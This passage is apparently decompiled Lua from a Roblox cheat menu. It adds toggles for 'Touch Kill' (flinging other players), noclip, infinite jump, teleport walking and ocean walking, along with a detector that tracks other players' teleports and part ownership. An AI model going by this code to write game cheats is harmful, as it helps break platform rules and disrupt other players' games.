		t2.value1:Notify({
			Title = "Anti Hold Item",
			Description = "OFF",
			Time = 1
		})
	end
end

AntiHoldItem:OnChanged(t1.value3)
t1.value1:AddToggle("AntiGucciCrush", {
	Text = "Anti Gucci/Crush",
	Default = false,
	Tooltip = "Anti Vehicle Toy Active"
})
t2.value8.AntiGucciCrush:OnChanged(function()
	AntiBlobUseT = t2.value8.AntiGucciCrush.Value

	if AntiBlobUseT then
		task.spawn(AntiBlobUseF)
		t2.value1:Notify({
			Title = "Anti Gucci/Crush",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Gucci/Crush",
			Description = "OFF",
			Time = 1
		})
	end
end)
t2.value113 = nil
t1.value1:AddToggle("TouchKill", {
	Text = "Touch Kill",
	Default = false,
	Tooltip = "Touch Kill"
})

local TouchKill = t2.value8.TouchKill

function t1.value3()
	if t2.value8.TouchKill.Value then
		if t2.value113 then
			t2.value113:Disconnect()
		end

		t2.value113 = t2.value78.Heartbeat:Connect(function()
			local Character = t2.value63.Character
			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChildOfClass("Humanoid")
			else
				Humanoid = Character
			end

			local Torso = Character and Character:FindFirstChild("Torso") or Character:FindFirstChild("UpperTorso")
			local Head

			if Character then
				Head = Character:FindFirstChild("Head")
			else
				Head = Character
			end

			if not (Character and (Humanoid and Torso)) then
				return
			end

			if Torso then
				Torso.CanCollide = false
			end

			if Head then
				Head.CanCollide = false
			end

			local IsHeld = t2.value63:FindFirstChild("IsHeld")

			if IsHeld then
				IsHeld = IsHeld.Value == true
			end

			if not IsHeld then
				Humanoid:Move(Vector3.one * 1e31)

				return
			end

			if Torso then
				Torso.CanCollide = true
			end

			if not Head then
				return
			end

			Head.CanCollide = true
		end)
		t2.value1:Notify({
			Title = "Entire",
			Description = "Touch Kill ON",
			Time = 1
		})

		return
	end

	if t2.value113 then
		t2.value113:Disconnect()
	end

	local Character = t2.value63.Character

	if not Character then
		t2.value1:Notify({
			Title = "Entire",
			Description = "Touch Kill OFF",
			Time = 1
		})

		return
	end

	local Torso = Character:FindFirstChild("Torso") or Character:FindFirstChild("UpperTorso")
	local Head = Character:FindFirstChild("Head")

	if Torso then
		Torso.CanCollide = true
	end

	if not Head then
		t2.value1:Notify({
			Title = "Entire",
			Description = "Touch Kill OFF",
			Time = 1
		})

		return
	end

	Head.CanCollide = true
	t2.value1:Notify({
		Title = "Entire",
		Description = "Touch Kill OFF",
		Time = 1
	})
end

TouchKill:OnChanged(t1.value3)
t1.value3 = t28.Main:AddRightGroupbox("Local Player Settings", "user")
t1.value3.AddDivider(t1.value3, "Local Player Settings")
t2.value114 = {}
t2.value115 = false
t1.value3:AddToggle("OceanWalk", {
	Text = "Ocean Walk",
	Default = false
})
t2.value8.OceanWalk:OnChanged(function()
	local Value = t2.value8.OceanWalk.Value
	local Parent

	if t2.value115 then
		for _, v in ipairs(t2.value114) do
			if v then
				Parent = v.Parent
			else
				Parent = v
			end

			if Parent then
				v.CanCollide = Value
			end
		end

		if Value then
			t2.value1:Notify({
				Title = "Player",
				Description = "Ocean Walk ON",
				Time = 1
			})
		else
			t2.value1:Notify({
				Title = "Player",
				Description = "Ocean Walk OFF",
				Time = 1
			})
		end

		return
	end

	local Map = t2.value35:FindFirstChild("Map")

	if Map then
		Map = Map:FindFirstChild("AlwaysHereTweenedObjects")
	end

	if Map then
		Map = Map:FindFirstChild("Ocean")
	end

	if Map then
		Map = Map:FindFirstChild("Object")
	end

	if Map then
		Map = Map:FindFirstChild("ObjectModel")
	end

	if not Map then
		t2.value1:Notify({
			Title = "Ocean Walk",
			Description = "Ocean not found",
			Time = 2
		})

		return
	end

	local GetDescendants = Map.GetDescendants

	for _, v in ipairs(GetDescendants(Map)) do
		local isBasePart

		if v.Name == "Ocean" then
			isBasePart = v:IsA("BasePart")
		else
			isBasePart = false
		end

		if isBasePart then
			local value114 = t2.value114

			table.insert(value114, v)
		end
	end

	for _, v in ipairs(t2.value114) do
		if v then
			Parent = v.Parent
		else
			Parent = v
		end

		if Parent then
			v.CanCollide = Value
		end
	end

	if Value then
		t2.value1:Notify({
			Title = "Player",
			Description = "Ocean Walk ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Player",
			Description = "Ocean Walk OFF",
			Time = 1
		})
	end
end)
t1.value3:AddToggle("TPWalk", {
	Text = "TP Walk",
	Default = false
}):AddKeyPicker("TPWalkKey", {
	Default = "Q",
	SyncToggleState = true,
	Mode = "Toggle",
	Text = "TP Walk Keybind",
	NoUI = false
})

local v982 = t1.value3:AddDependencyBox()

v982:SetupDependencies({
	{ t2.value8.TPWalk, true }
})
v982:AddSlider("TPWalkSpeed", {
	Text = "TP Walk Speed",
	Default = 5,
	Min = 1,
	Max = 50,
	Rounding = 0
})
t1.value1 = t2.value8.TPWalk
t1.value1:OnChanged(function()
	if t2.value8.TPWalk.Value then
		t2.value1:Notify({
			Title = "Player",
			Description = "TP Walk ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Player",
			Description = "TP Walk OFF",
			Time = 1
		})
	end
end)
t1.value3:AddToggle("InfiniteJump", {
	Text = "Infinite Jump",
	Default = false
})
t1.value2 = t2.value8
t1.value1 = t1.value2.InfiniteJump
t1.value1:OnChanged(function()
	if t2.value8.InfiniteJump.Value then
		t2.value1:Notify({
			Title = "Player",
			Description = "Infinite Jump ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Player",
			Description = "Infinite Jump OFF",
			Time = 1
		})
	end
end)
t1.value3:AddToggle("Noclip", {
	Text = "Noclip",
	Default = false
})
t1.value1 = t2.value8.Noclip
t1.value1:OnChanged(function()
	if t2.value8.Noclip.Value then
		t2.value1:Notify({
			Title = "Player",
			Description = "Noclip ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Player",
			Description = "Noclip OFF",
			Time = 1
		})
	end
end)
t2.value116 = {
	Enabled = true
}

local RunService = game:GetService("RunService")

t1.value1 = game:GetService("Players").LocalPlayer
t2.value117 = t1.value1
t1.value1 = workspace.CurrentCamera
t2.value118 = t1.value1
t2.value119 = false
t2.value120 = nil
t2.value121 = nil
t2.value122 = nil
t2.value123 = nil
t2.value124 = nil
t2.value125 = nil
t1.value1 = CFrame.new(1, 0.5, 0)
t1.value2 = CFrame.Angles(0, 1.5707963267948966, 0)
t2.value126 = t1.value1 * t1.value2
t1.value1 = 1.5707963267948966
t2.value127 = t1.value1
t1.value2 = 0.17453292519943295
t2.value128 = t1.value2
t1.value1 = -0.4363323129985824
t2.value129 = t1.value1
t1.value1 = CFrame.new(1.6, 1, -0.15)
t2.value130 = t1.value1
t1.value1 = CFrame.new(1.5, 0.9, 0)
t2.value131 = t1.value1
t1.value1 = CFrame.new(1.2, 0.5, -0.5)
t2.value132 = t1.value1
t1.value2 = CFrame.new(1.5, 0.9, 0)
t2.value133 = t1.value2

local cFrame = CFrame.Angles(t2.value127, 0, 0)

function t1.value1()
	local Character = t2.value117.Character

	if not Character then
		t2.value121 = nil
		t2.value122 = nil
		t2.value123 = nil
		t2.value124 = nil
		t2.value125 = nil

		return
	end

	t2.value121 = Character:FindFirstChild("Torso")

	local v986 = t2
	local value121 = t2.value121

	if not value121 then
		v986.value122 = value121
		t2.value123 = Character:FindFirstChild("Left Arm")
		t2.value124 = Character:FindFirstChild("Right Arm")
		t2.value125 = Character:FindFirstChild("Head")

		return
	end

	value121 = t2.value121:FindFirstChild("Right Shoulder")
	v986.value122 = value121
	t2.value123 = Character:FindFirstChild("Left Arm")
	t2.value124 = Character:FindFirstChild("Right Arm")
	t2.value125 = Character:FindFirstChild("Head")
end

t2.value134 = cFrame
t2.value135 = t1.value1
t1.value1 = t2.value117.CharacterAdded
t1.value1:Connect(function(p61)
	p61:WaitForChild("Torso", 10)
	task.wait(0.5)
	t2.value135()
end)

if t2.value117.Character then
	t2.value135()
end

RunService.RenderStepped:Connect(function()
	if not t2.value116.Enabled then
		return
	end

	if not (t2.value121 and t2.value121.Parent) then
		t2.value135()

		if not t2.value121 then
			return
		end
	end

	local value123 = t2.value123

	if value123 then
		value123 = t2.value123.Parent
	end

	if value123 then
		t2.value123.LocalTransparencyModifier = 0
	end

	local value124 = t2.value124

	if value124 then
		value124 = t2.value124.Parent
	end

	if value124 then
		t2.value124.LocalTransparencyModifier = 0
	end

	if not t2.value119 then
		return
	end

	if not (t2.value122 and t2.value122.Parent) then
		return
	end

	local v990

	if t2.value125 then
		v990 = (t2.value118.CFrame.Position - t2.value125.Position).Magnitude < 2
	else
		v990 = false
	end

	if v990 then
		local LookVector = t2.value118.CFrame.LookVector
		local v992 = t2.value121.CFrame:VectorToObjectSpace(LookVector)
		local cFrame2 = CFrame.lookAt(Vector3.zero, v992)

		t2.value122.C0 = t2.value130 * cFrame2 * t2.value134

		return
	end

	local WorldPosition = nil
	local Parent = t2.value120 and t2.value120.Parent

	if Parent then
		Parent = t2.value120.Attachment1
	end

	local Unit, v997, cFrame2, Y, v1000

	if not Parent then
		if WorldPosition then
			Unit = (WorldPosition - (t2.value121.CFrame * t2.value133).Position).Unit
			v997 = t2.value121.CFrame:VectorToObjectSpace(Unit)
			cFrame2 = CFrame.lookAt(Vector3.zero, v997)
			t2.value122.C0 = t2.value131 * cFrame2 * t2.value134
		else
			Y = t2.value118.CFrame.LookVector.Y
			v1000 = math.asin(Y)
			t2.value122.C0 = t2.value132 * CFrame.Angles(t2.value127 + v1000, t2.value128, t2.value129)
		end

		return
	end

	local Attachment1 = t2.value120.Attachment1

	if not Attachment1.Parent then
		if WorldPosition then
			Unit = (WorldPosition - (t2.value121.CFrame * t2.value133).Position).Unit
			v997 = t2.value121.CFrame:VectorToObjectSpace(Unit)
			cFrame2 = CFrame.lookAt(Vector3.zero, v997)
			t2.value122.C0 = t2.value131 * cFrame2 * t2.value134
		else
			Y = t2.value118.CFrame.LookVector.Y
			v1000 = math.asin(Y)
			t2.value122.C0 = t2.value132 * CFrame.Angles(t2.value127 + v1000, t2.value128, t2.value129)
		end

		return
	end

	WorldPosition = Attachment1.WorldPosition

	if WorldPosition then
		Unit = (WorldPosition - (t2.value121.CFrame * t2.value133).Position).Unit
		v997 = t2.value121.CFrame:VectorToObjectSpace(Unit)
		cFrame2 = CFrame.lookAt(Vector3.zero, v997)
		t2.value122.C0 = t2.value131 * cFrame2 * t2.value134
	else
		Y = t2.value118.CFrame.LookVector.Y
		v1000 = math.asin(Y)
		t2.value122.C0 = t2.value132 * CFrame.Angles(t2.value127 + v1000, t2.value128, t2.value129)
	end
end)

function t2.value136(_, p62)
	if not (t2.value122 and t2.value122.Parent) then
		t2.value135()
	end

	if not t2.value122 then
		return
	end

	if p62 then
		return
	end

	t2.value122.C0 = t2.value126
end
function t2.value137(p63)
	local Character = t2.value117.Character

	if not Character then
		return
	end

	local Attachment0 = p63.Attachment0

	if Attachment0 then
		Attachment0 = p63.Attachment0.Parent
	end

	if not Attachment0 then
		return
	end

	local Parent = p63.Attachment0.Parent
	local v1005

	if Parent.Name == "CamPart" then
		v1005 = Parent.Parent == Character
	else
		v1005 = false
	end

	local value124 = v1005 and (t2.value124 or Character:FindFirstChild("Right Arm"))

	if not value124 then
		return
	end

	local RightArmBeamAttach = value124:FindFirstChild("RightArmBeamAttach") or Instance.new("Attachment")

	RightArmBeamAttach.Name = "RightArmBeamAttach"
	RightArmBeamAttach.Position = Vector3.new(0, -1, 0)
	RightArmBeamAttach.Parent = value124
	task.defer(function()
		p63.Attachment0 = RightArmBeamAttach
		t2.value136(Character, true)
	end)
	p63.AncestryChanged:Connect(function()
		if p63:IsDescendantOf(workspace) then
			return
		end

		local v1008 = Character

		t2.value136(v1008, false)
	end)
end

workspace.DescendantAdded:Connect(function(descendant)
	if not t2.value116.Enabled then
		return
	end

	local isBeam = descendant:IsA("Beam")

	if isBeam then
		isBeam = descendant.Name == "GrabBeam"
	end

	if not isBeam then
		return
	end

	task.defer(function()
		t2.value137(descendant)
	end)
end)

function _G.ToggleRealisticFP(p64)
	t2.value116.Enabled = p64

	if p64 or not t2.value122 then
		return
	end

	t2.value122.C0 = t2.value126
end

t1.value1 = {
	AudioConnection = nil,
	WaveAmbient = nil,
	UnderwaterAmbient = nil,
	SplashSFX = nil,
	OriginalWaterProps = {}
}
t2.value138 = nil
t2.value138 = t1.value1

function t2.value139(p65)
	local Terrain = workspace.Terrain
	local Map = workspace:FindFirstChild("Map")
	local AlwaysHereTweenedObjects

	if Map then
		AlwaysHereTweenedObjects = Map:FindFirstChild("AlwaysHereTweenedObjects")

		if AlwaysHereTweenedObjects then
			AlwaysHereTweenedObjects = Map.AlwaysHereTweenedObjects:FindFirstChild("Ocean") and Map.AlwaysHereTweenedObjects.Ocean:FindFirstChild("Object")

			if AlwaysHereTweenedObjects then
				AlwaysHereTweenedObjects = Map.AlwaysHereTweenedObjects.Ocean.Object:FindFirstChild("ObjectModel")
			end
		end
	else
		AlwaysHereTweenedObjects = Map
	end

	local n2 = 200
	local vector3 = Vector3.new(0, -12.5 - n2 / 2, 0)
	local vector32 = Vector3.new(750, n2, 750)

	if p65 then
		if AlwaysHereTweenedObjects then
			for _, child in pairs(AlwaysHereTweenedObjects:GetChildren()) do
				if child:IsA("BasePart") then
					child.Transparency = 1
				end
			end
		end

		t2.value138.OriginalWaterProps = {
			WaveSize = Terrain.WaterWaveSize,
			WaveSpeed = Terrain.WaterWaveSpeed,
			Reflectance = Terrain.WaterReflectance,
			Transparency = Terrain.WaterTransparency,
			Color = Terrain.WaterColor
		}
		Terrain.WaterWaveSize = 20
		Terrain.WaterWaveSpeed = 10
		Terrain.WaterReflectance = 1
		Terrain.WaterTransparency = 0.1
		Terrain.WaterColor = Color3.fromRGB(0, 25, 40)

		for i = 0, 7 do
			local v1019 = i

			for i2 = 0, 7 do
				local v1021 = -4000 + v1019 * 1000 + 500
				local v1022 = i2 * 1000 + -4000 + 500
				local vector33 = Vector3.new(v1021, -12.5 - n2 / 2, v1022)
				local vector34 = Vector3.new(1000, n2, 1000)
				local CFrame_ = CFrame

				Terrain.FillBlock(Terrain, CFrame_.new(vector33), vector34, Enum.Material.Water)
			end
		end

		Terrain:FillBlock(CFrame.new(vector3), vector32, Enum.Material.Air)

		local SoundService = game:GetService("SoundService")
		local CurrentCamera = workspace.CurrentCamera

		t2.value138.WaveAmbient = Instance.new("Sound")
		t2.value138.WaveAmbient.Name = "OceanWaveAmbient"
		t2.value138.WaveAmbient.SoundId = "rbxassetid://131586509457092"
		t2.value138.WaveAmbient.Volume = 0
		t2.value138.WaveAmbient.Looped = true
		t2.value138.WaveAmbient.Parent = SoundService
		t2.value138.WaveAmbient:Play()
		t2.value138.UnderwaterAmbient = Instance.new("Sound")
		t2.value138.UnderwaterAmbient.Name = "OceanUnderwaterAmbient"
		t2.value138.UnderwaterAmbient.SoundId = "rbxassetid://138500942436280"
		t2.value138.UnderwaterAmbient.Volume = 0
		t2.value138.UnderwaterAmbient.Looped = true
		t2.value138.UnderwaterAmbient.Parent = SoundService
		t2.value138.UnderwaterAmbient:Play()
		t2.value138.SplashSFX = Instance.new("Sound")
		t2.value138.SplashSFX.Name = "OceanSplashSFX"
		t2.value138.SplashSFX.SoundId = "rbxassetid://9114697037"
		t2.value138.SplashSFX.Volume = 1
		t2.value138.SplashSFX.Looped = false
		t2.value138.SplashSFX.Parent = SoundService

		local function v1028(p66, p67, p68)
			local v1029 = math.max(math.abs(p66) - 4000, 0)
			local v1030 = math.abs(p68) - 4000
			local v1031 = math.max(v1030, 0)
			local n3 = 0
			local n4 = 0
			local v1034

			if math.abs(p66) < 375 then
				v1034 = math.abs(p68) < 375
			else
				v1034 = false
			end

			if v1034 then
				n3 = 375 - math.abs(p66)
				n4 = 375 - math.abs(p68)
			end

			local sqrt = math.sqrt
			local v1036 = v1031 * v1031
			local v1037 = sqrt(v1029 * v1029 + v1036)

			if not (n3 > 0 and true or n4 > 0) then
				v1059 = p67 - -12.5
				v1060 = math.max(v1059, 0)

				return math.sqrt(v1037 * v1037 + v1060 * v1060)
			end

			v1037 = math.min(n3, n4)

			local v1038 = p67 - -12.5
			local v1039 = math.max(v1038, 0)

			return math.sqrt(v1037 * v1037 + v1039 * v1039)
		end

		local volume = 0
		local volume2 = 0

		t2.value138.AudioConnection = t2.value78.RenderStepped:Connect(function(dt)
			local Position = CurrentCamera.CFrame.Position
			local X = Position.X
			local Y = Position.Y
			local Z = Position.Z
			local v1046

			if Y > -12.5 then
				v1046 = false
			else
				local v1047

				if math.abs(X) < 375 then
					v1047 = math.abs(Z) < 375
				else
					v1047 = false
				end

				if v1047 then
					v1046 = false
				else
					v1046 = math.abs(X) <= 4000 and math.abs(Z) <= 4000
				end
			end

			local v1048 = v1028(X, Y, Z)
			local n5 = 0
			local n6

			if v1046 then
				n5 = 0
				n6 = 0.8
			else
				if v1048 < 80 then
					local v1051 = 1 - v1048 / 80

					n5 = v1051 * v1051 * 0.6
				end

				n6 = 0
			end

			local v1052 = dt * 3
			local v1053 = math.clamp(v1052, 0, 1)

			volume = volume + (n5 - volume) * v1053
			volume2 = volume2 + (n6 - volume2) * v1053

			if volume < 0.005 then
				volume = 0
			end

			if volume2 < 0.005 then
				volume2 = 0
			end

			if t2.value138.WaveAmbient then
				t2.value138.WaveAmbient.Volume = volume
			end

			if t2.value138.UnderwaterAmbient then
				t2.value138.UnderwaterAmbient.Volume = volume2
			end

			if v1046 == false then
				return
			end

			local SplashSFX = t2.value138.SplashSFX

			if SplashSFX then
				SplashSFX = not t2.value138.SplashSFX.IsPlaying
			end

			if not SplashSFX then
				return
			end

			t2.value138.SplashSFX:Play()
		end)

		return
	end

	if AlwaysHereTweenedObjects then
		local GetChildren = AlwaysHereTweenedObjects.GetChildren

		for _, v in pairs(GetChildren(AlwaysHereTweenedObjects)) do
			if v:IsA("BasePart") then
				v.Transparency = 0
			end
		end
	end

	local v1058, v1061, v1062, vector33, vector34

	if not t2.value138.OriginalWaterProps.WaveSize then
		for i = 0, 7 do
			v1058 = i

			for i2 = 0, 7 do
				v1061 = -4000 + v1058 * 1000 + 500
				v1062 = i2 * 1000 + -4000 + 500
				vector33 = Vector3.new(v1061, -12.5 - n2 / 2, v1062)
				vector34 = Vector3.new(1000, n2, 1000)
				Terrain:FillBlock(CFrame.new(vector33), vector34, Enum.Material.Air)
			end
		end

		if t2.value138.AudioConnection then
			t2.value138.AudioConnection:Disconnect()
			t2.value138.AudioConnection = nil
		end

		if t2.value138.WaveAmbient then
			t2.value138.WaveAmbient:Stop()
			t2.value138.WaveAmbient:Destroy()
			t2.value138.WaveAmbient = nil
		end

		if t2.value138.UnderwaterAmbient then
			t2.value138.UnderwaterAmbient:Stop()
			t2.value138.UnderwaterAmbient:Destroy()
			t2.value138.UnderwaterAmbient = nil
		end

		if not t2.value138.SplashSFX then
			return
		end

		t2.value138.SplashSFX:Stop()
		t2.value138.SplashSFX:Destroy()
		t2.value138.SplashSFX = nil

		return
	end

	Terrain.WaterWaveSize = t2.value138.OriginalWaterProps.WaveSize
	Terrain.WaterWaveSpeed = t2.value138.OriginalWaterProps.WaveSpeed
	Terrain.WaterReflectance = t2.value138.OriginalWaterProps.Reflectance
	Terrain.WaterTransparency = t2.value138.OriginalWaterProps.Transparency
	Terrain.WaterColor = t2.value138.OriginalWaterProps.Color

	for i = 0, 7 do
		v1058 = i

		for i2 = 0, 7 do
			v1061 = -4000 + v1058 * 1000 + 500
			v1062 = i2 * 1000 + -4000 + 500
			vector33 = Vector3.new(v1061, -12.5 - n2 / 2, v1062)
			vector34 = Vector3.new(1000, n2, 1000)
			Terrain:FillBlock(CFrame.new(vector33), vector34, Enum.Material.Air)
		end
	end

	if t2.value138.AudioConnection then
		t2.value138.AudioConnection:Disconnect()
		t2.value138.AudioConnection = nil
	end

	if t2.value138.WaveAmbient then
		t2.value138.WaveAmbient:Stop()
		t2.value138.WaveAmbient:Destroy()
		t2.value138.WaveAmbient = nil
	end

	if t2.value138.UnderwaterAmbient then
		t2.value138.UnderwaterAmbient:Stop()
		t2.value138.UnderwaterAmbient:Destroy()
		t2.value138.UnderwaterAmbient = nil
	end

	if not t2.value138.SplashSFX then
		return
	end

	t2.value138.SplashSFX:Stop()
	t2.value138.SplashSFX:Destroy()
	t2.value138.SplashSFX = nil
end

t1.value3:AddToggle("RealisticOcean", {
	Text = "Realistic Ocean",
	Default = false,
	Tooltip = "Generates a realistic terrain ocean with 3D underwater sound"
})
t2.value8.RealisticOcean:OnChanged(function()
	local Value = t2.value8.RealisticOcean.Value

	task.spawn(function()
		t2.value139(Value)
	end)

	if Value then
		t2.value1:Notify({
			Title = "Player",
			Description = "Realistic Ocean ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Player",
			Description = "Realistic Ocean OFF",
			Time = 1
		})
	end
end)
t1.value3:AddToggle("RealisticFP", {
	Text = "Realistic First Person",
	Default = true,
	Tooltip = "Realistic arm tracking"
})
t2.value8.RealisticFP:OnChanged(function()
	if not _G.ToggleRealisticFP then
		return
	end

	_G.ToggleRealisticFP(t2.value8.RealisticFP.Value)
	t2.value1:Notify({
		Title = "Player",
		Description = "Realistic FP " .. t2.value8.RealisticFP.Value and "ON" or "OFF",
		Time = 1
	})
end)

function t1.value1()
	t2.value45()
	task.wait(0.1)

	if t2.value44.Connection then
		t2.value44.Connection:Disconnect()
		t2.value44.Connection = nil
	end

	if not t2.value6 then
		t2.value1:Notify({
			Title = "Player",
			Description = "Third Person",
			Time = 1
		})

		return
	end

	t2.value6.CameraMaxZoomDistance = 128
	t2.value6.DevCameraOcclusionMode = Enum.DevCameraOcclusionMode.Zoom
	t2.value1:Notify({
		Title = "Player",
		Description = "Third Person",
		Time = 1
	})
end

t1.value3:AddButton({
	Text = "Third Person",
	Func = t1.value1,
	Tooltip = "You can Third Person!"
})
t2.value140 = false
t2.value141 = false
t2.value142 = {}
t2.value143 = {}
t2.value144 = {}
t2.value145 = ""
t2.value146 = nil
t1.value2 = t28.Main:AddRightGroupbox("Target Detector", "radar")
t2.value147 = t1.value2
t2.value147:AddDivider("Target Detector")
t1.value2 = t2.value147
t1.value3 = t1.value2.AddToggle

function t1.value1(p69)
	t2.value140 = p69

	if p69 then
		return
	end

	table.clear(t2.value142)

	if t2.value8.SelectTargetCheck.Value then
		return
	end

	t2.value146 = nil

	if not _G.UpdateHackerUI then
		return
	end

	_G.UpdateHackerUI(nil)
end

t1.value3(t1.value2, "TPDetectorToggle", {
	Text = "Anti Cheater",
	Default = false,
	Tooltip = "Anti Cheater",
	Callback = t1.value1
})
t1.value2 = t2.value147
t1.value3 = t1.value2.AddToggle

function t1.value1(p70)
	t2.value141 = p70

	if p70 then
		return
	end

	local v1068 = not t2.value8.SelectTargetCheck.Value

	if v1068 then
		v1068 = not t2.value140
	end

	if not v1068 then
		return
	end

	t2.value146 = nil

	if not _G.UpdateHackerUI then
		return
	end

	_G.UpdateHackerUI(nil)
end

t1.value3(t1.value2, "SetOwnerToggle", {
	Text = "Anti Owner",
	Default = false,
	Tooltip = "Anti Owner.",
	Callback = t1.value1
})
t1.value2 = t2.value147
t1.value3 = t1.value2.AddToggle

function t1.value1(p71)
	if p71 then
		local value55 = t2.value55

		if value55 then
			value55 = t2.value55.Target
		end

		if not value55 then
			t2.value1:Notify({
				Title = "Detector",
				Description = "Select Target check ON",
				Time = 1
			})

			return
		end

		t2.value146 = t2.value55.Target

		if not _G.UpdateHackerUI then
			t2.value1:Notify({
				Title = "Detector",
				Description = "Select Target check ON",
				Time = 1
			})

			return
		end

		_G.UpdateHackerUI(t2.value146)
		t2.value1:Notify({
			Title = "Detector",
			Description = "Select Target check ON",
			Time = 1
		})
	else
		t2.value146 = nil

		if not _G.UpdateHackerUI then
			t2.value1:Notify({
				Title = "Detector",
				Description = "Select Target check Off",
				Time = 1
			})

			return
		end

		_G.UpdateHackerUI(nil)
		t2.value1:Notify({
			Title = "Detector",
			Description = "Select Target check Off",
			Time = 1
		})
	end
end

t1.value3(t1.value2, "SelectTargetCheck", {
	Text = "Select Target check",
	Default = false,
	Tooltip = "Select Target check",
	Callback = t1.value1
})
t2.value147:AddDivider("Player State")
t2.value148 = nil
pcall(function()
	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, 0, 0, 75)
	Frame.BackgroundTransparency = 1
	Frame.Parent = t2.value147.Container
	t2.value148 = Instance.new("ImageLabel")
	t2.value148.Size = UDim2.new(0, 60, 0, 60)
	t2.value148.Position = UDim2.new(0.5, -30, 0, 8)
	t2.value148.BackgroundTransparency = 1
	t2.value148.Image = ""
	t2.value148.Parent = Frame

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(1, 0)
	UICorner.Parent = t2.value148
end)
t1.value1 = t2.value147:AddLabel("Enemy: Waiting...")
t2.value149 = t1.value1
t1.value1 = t2.value147:AddLabel("Health: -")
t2.value150 = t1.value1
t1.value2 = t2.value147:AddLabel("Status: -")
t2.value151 = t1.value2
t1.value1 = t2.value147:AddLabel("Location: -")
t2.value152 = t1.value1
t1.value1 = t2.value147:AddLabel("Local Owner : None")
t2.value153 = t1.value1
t1.value1 = t2.value147:AddLabel("Packet Owner : 0")
t2.value154 = t1.value1
t1.value1 = t2.value147:AddLabel("Enemy\'s Owner : None")
t2.value155 = t1.value1

local function v1072(p72)
	return ({
		[Enum.HumanoidStateType.Jumping] = "Jumping",
		[Enum.HumanoidStateType.Freefall] = "Air",
		[Enum.HumanoidStateType.Running] = "Ground",
		[Enum.HumanoidStateType.RunningNoPhysics] = "No Gravity",
		[Enum.HumanoidStateType.Seated] = "Sit",
		[Enum.HumanoidStateType.Dead] = "Death"
	})[p72] or "Walking"
end

t1.value2 = _G

function t1.value1(p73)
	if p73 then
		if not t2.value148 then
			t2.value149:SetText("Sensor: " .. p73.DisplayName)
			v1100 = t2.value144[p73.UserId] or 0
			t2.value154:SetText("Owner Sent Count: " .. v1100)

			return
		end

		t2.value148.Image = "rbxthumb://type=AvatarHeadShot&id=" .. p73.UserId .. "&w=150&h=150"
		t2.value149:SetText("Sensor: " .. p73.DisplayName)

		local ownerSentCount = t2.value144[p73.UserId] or 0

		t2.value154:SetText("Owner Sent Count: " .. ownerSentCount)
	else
		if not t2.value148 then
			t2.value149:SetText("Enemy: Waiting...")
			t2.value150:SetText("Health: -")
			t2.value151:SetText("Status: -")
			t2.value152:SetText("Location: -")
			t2.value154:SetText("Packet Count: 0")
			t2.value155:SetText("Enemy\'s Owner: None")

			return
		end

		t2.value148.Image = ""
		t2.value149:SetText("Enemy: Waiting...")
		t2.value150:SetText("Health: -")
		t2.value151:SetText("Status: -")
		t2.value152:SetText("Location: -")
		t2.value154:SetText("Packet Count: 0")
		t2.value155:SetText("Enemy\'s Owner: None")
	end
end

t1.value2.UpdateHackerUI = t1.value1
t1.value2 = t2.value78.Heartbeat

function t1.value1()
	local now = tick()
	local Character = t2.value6.Character

	if Character then
		Character = Character:FindFirstChild("Head")
	end

	local v1076 = false
	local s5 = ""

	if t2.value141 and Character then
		local PartOwner = Character:FindFirstChild("PartOwner")
		local v1079

		if PartOwner then
			v1079 = PartOwner.Value ~= ""
		else
			v1079 = PartOwner
		end

		if v1079 then
			local Value = PartOwner.Value

			s5 = tostring(Value)
			v1076 = true
		end
	end

	if t2.value141 then
		if v1076 then
			local v1081 = t2.value36:FindFirstChild(s5)
			local DisplayName

			if v1081 then
				DisplayName = v1081.DisplayName or s5
			else
				DisplayName = s5
			end

			t2.value153:SetText("Local Owner : <font color=\'#FF0000\'>" .. DisplayName .. "</font>")
		else
			t2.value153:SetText("Local Owner : <font color=\'#00FF00\'>Safe</font>")
		end
	else
		t2.value153:SetText("Local Owner : None")
		t2.value145 = ""
	end

	local value141 = t2.value141 and v1076 and t2.value36:FindFirstChild(s5)

	if value141 then
		if t2.value145 ~= s5 then
			t2.value144[value141.UserId] = (t2.value144[value141.UserId] or 0) + 1
		end

		local v1084 = t2.value146 ~= value141 and not t2.value8.SelectTargetCheck.Value

		if v1084 then
			v1084 = not t2.value140
		end

		if v1084 then
			t2.value146 = value141
			_G.UpdateHackerUI(value141)

			local Sound = Instance.new("Sound")

			Sound.SoundId = "rbxassetid://134881862056957"
			Sound.Volume = 1
			Sound.Parent = game:GetService("SoundService")
			Sound:Play()
			Sound.Ended:Once(function()
				Sound:Destroy()
			end)
			t2.value1:Notify("Owner Sensor: " .. value141.DisplayName, 4)
		end
	end

	if t2.value140 then
		local ipairs_ = ipairs
		local value36 = t2.value36

		for _, player in ipairs_(value36.GetPlayers(value36)) do
			if player ~= t2.value6 then
				local Character2 = player.Character
				local HumanoidRootPart

				if Character2 then
					HumanoidRootPart = Character2:FindFirstChild("HumanoidRootPart")
				else
					HumanoidRootPart = Character2
				end

				local Humanoid

				if Character2 then
					Humanoid = Character2:FindFirstChild("Humanoid")
				else
					Humanoid = Character2
				end

				if Character2 then
					if HumanoidRootPart then
						if Humanoid then
							if Humanoid.Health > 0 then
								Humanoid = not Humanoid.Sit
							else
								Humanoid = false
							end
						end
					else
						Humanoid = HumanoidRootPart
					end
				else
					Humanoid = Character2
				end

				if Humanoid then
					if t2.value142[player] then
						local v1093 = t2.value142[player]
						local Position = HumanoidRootPart.Position
						local v1095 = Position - v1093.LastPos
						local Magnitude = v1095.Magnitude
						local v1097 = now - v1093.LastMoveTime

						if v1097 > 0 then
							local v1098

							if v1097 < 0.3 and Magnitude > 120 then
								local Y = v1095.Y

								v1098 = math.abs(Y) < 200
							else
								v1098 = false
							end

							if v1098 then
								v1093.TPCount = v1093.TPCount + 1

								if v1093.TPCount >= 2 then
									if now - (t2.value143[player] or 0) > 5 then
										t2.value143[player] = now

										local Sound = Instance.new("Sound")

